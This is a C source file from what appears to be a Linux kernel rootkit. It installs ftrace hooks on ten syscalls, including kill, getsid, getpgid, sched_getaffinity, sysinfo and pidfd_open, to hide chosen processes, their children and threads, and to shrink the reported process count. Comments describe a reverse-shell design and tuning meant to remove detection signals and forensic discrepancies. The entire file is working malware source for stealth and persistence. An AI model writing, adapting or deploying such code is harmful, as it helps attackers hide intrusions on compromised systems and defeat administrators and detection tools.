#include "../include/core.h"
#include "../include/become_root.h"
#include "../ftrace/ftrace_helper.h"
#include "../include/hidden_pids.h"

static asmlinkage long (*orig_kill)(const struct pt_regs *);
static asmlinkage long (*orig_getsid)(const struct pt_regs *);
static asmlinkage long (*orig_sched_getaffinity)(const struct pt_regs *);
static asmlinkage long (*orig_sched_getparam)(const struct pt_regs *);
static asmlinkage long (*orig_sched_getscheduler)(const struct pt_regs *);
static asmlinkage long (*orig_sched_rr_get_interval)(const struct pt_regs *);
static asmlinkage long (*orig_sysinfo)(const struct pt_regs *);
static asmlinkage long (*orig_pidfd_open)(const struct pt_regs *);
static asmlinkage long (*orig_getpgid)(const struct pt_regs *);
static asmlinkage long (*orig_getpgrp)(const struct pt_regs *);

static inline bool should_hide_pid_by_int(int pid)
{
    if (pid <= 0)
        return false;

    return is_hidden_pid(pid) || is_child_pid(pid) || pid_is_thread(pid);
}

static notrace asmlinkage long hook_kill(const struct pt_regs *regs) {
    int pid = (int)regs->di;
    int signal = (int)regs->si;

    /* revshell-only design: no manual privesc path exists anymore.
     * kill -59 is now a plain RT signal passed through to the kernel —
     * the W1 detection oracle is dead by removal, not by masking. */

    if (signal == 0 && should_hide_pid_by_int(pid))
        return -ESRCH;

    if (!orig_kill)
        return -ENOSYS;

    return orig_kill(regs);
}

static notrace asmlinkage long hook_pidfd_open(const struct pt_regs *regs)
{
    int pid = (int)regs->di;
    
    if (should_hide_pid_by_int(pid))
        return -ESRCH;
    
    if (!orig_pidfd_open)
        return -ENOSYS;
    
    return orig_pidfd_open(regs);
}

static notrace asmlinkage long hook_getsid(const struct pt_regs *regs)
{
    int pid = (int)regs->di;
    if (should_hide_pid_by_int(pid))
        return -ESRCH;
    if (!orig_getsid)
        return -ENOSYS;
    return orig_getsid(regs);
}

static notrace asmlinkage long hook_sched_getaffinity(const struct pt_regs *regs)
{
    int pid = (int)regs->di;
    if (should_hide_pid_by_int(pid))
        return -ESRCH;
    if (!orig_sched_getaffinity)
        return -ENOSYS;
    return orig_sched_getaffinity(regs);
}

static notrace asmlinkage long hook_sched_getparam(const struct pt_regs *regs)
{
    int pid = (int)regs->di;
    if (should_hide_pid_by_int(pid))
        return -ESRCH;
    if (!orig_sched_getparam)
        return -ENOSYS;
    return orig_sched_getparam(regs);
}

static notrace asmlinkage long hook_sched_getscheduler(const struct pt_regs *regs)
{
    int pid = (int)regs->di;
    if (should_hide_pid_by_int(pid))
        return -ESRCH;
    if (!orig_sched_getscheduler)
        return -ENOSYS;
    return orig_sched_getscheduler(regs);
}

static notrace asmlinkage long hook_sched_rr_get_interval(const struct pt_regs *regs)
{
    int pid = (int)regs->di;
    if (should_hide_pid_by_int(pid))
        return -ESRCH;
    if (!orig_sched_rr_get_interval)
        return -ENOSYS;
    return orig_sched_rr_get_interval(regs);
}

static notrace asmlinkage long hook_sysinfo(const struct pt_regs *regs)
{
    void __user *user_info = (void __user *)regs->di;
    long ret;

    if (!user_info || !orig_sysinfo)
        return orig_sysinfo ? orig_sysinfo(regs) : -ENOSYS;

    ret = orig_sysinfo(regs);
    if (ret != 0)
        return ret;

    {
        struct sysinfo kinfo;
        if (copy_from_user(&kinfo, user_info, sizeof(kinfo)) != 0)
            return ret;

        {
            /* U6 fix: subtract only PIDs that are still alive — the
             * arrays retain dead entries, raw counts over-report and
             * leave a reconciliation delta (measured 128 in §10) */
            int hidden_nr = hidden_live_count();
            if (hidden_nr > 0 && (int)kinfo.procs > hidden_nr)
                kinfo.procs -= hidden_nr;
        }

        copy_to_user(user_info, &kinfo, sizeof(kinfo));
    }

    return ret;
}

static notrace asmlinkage long hook_getpgid(const struct pt_regs *regs)
{
    int pid = (int)regs->di;

    if (pid == 0) {
        if (!current)
            return orig_getpgid ? orig_getpgid(regs) : -ENOSYS;
        pid = current->tgid;
    }

    if (should_hide_pid_by_int(pid))
        return -ENOENT;

    if (!orig_getpgid)
        return -ENOSYS;

    return orig_getpgid(regs);
}

static notrace asmlinkage long hook_getpgrp(const struct pt_regs *regs)
{
    if (current && should_hide_pid_by_int(current->tgid))
        return -ENOENT;

    if (!orig_getpgrp)
        return -ENOSYS;

    return orig_getpgrp(regs);
}


static struct ftrace_hook hooks[] = {
    HOOK("__x64_sys_kill", hook_kill, &orig_kill),
    HOOK("__x64_sys_getpgid", hook_getpgid, &orig_getpgid),
    HOOK("__x64_sys_getpgrp", hook_getpgrp, &orig_getpgrp),
    HOOK("__x64_sys_getsid", hook_getsid, &orig_getsid),
    HOOK("__x64_sys_sched_getaffinity", hook_sched_getaffinity, &orig_sched_getaffinity),
    HOOK("__x64_sys_sched_getparam", hook_sched_getparam, &orig_sched_getparam),
    HOOK("__x64_sys_sched_getscheduler", hook_sched_getscheduler, &orig_sched_getscheduler),
    HOOK("__x64_sys_sched_rr_get_interval", hook_sched_rr_get_interval, &orig_sched_rr_get_interval),
    HOOK("__x64_sys_sysinfo", hook_sysinfo, &orig_sysinfo),
    HOOK("__x64_sys_pidfd_open", hook_pidfd_open, &orig_pidfd_open),
};

notrace int become_root_init(void) {
    return fh_install_hooks(hooks, ARRAY_SIZE(hooks));
}

notrace void become_root_exit(void) {
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
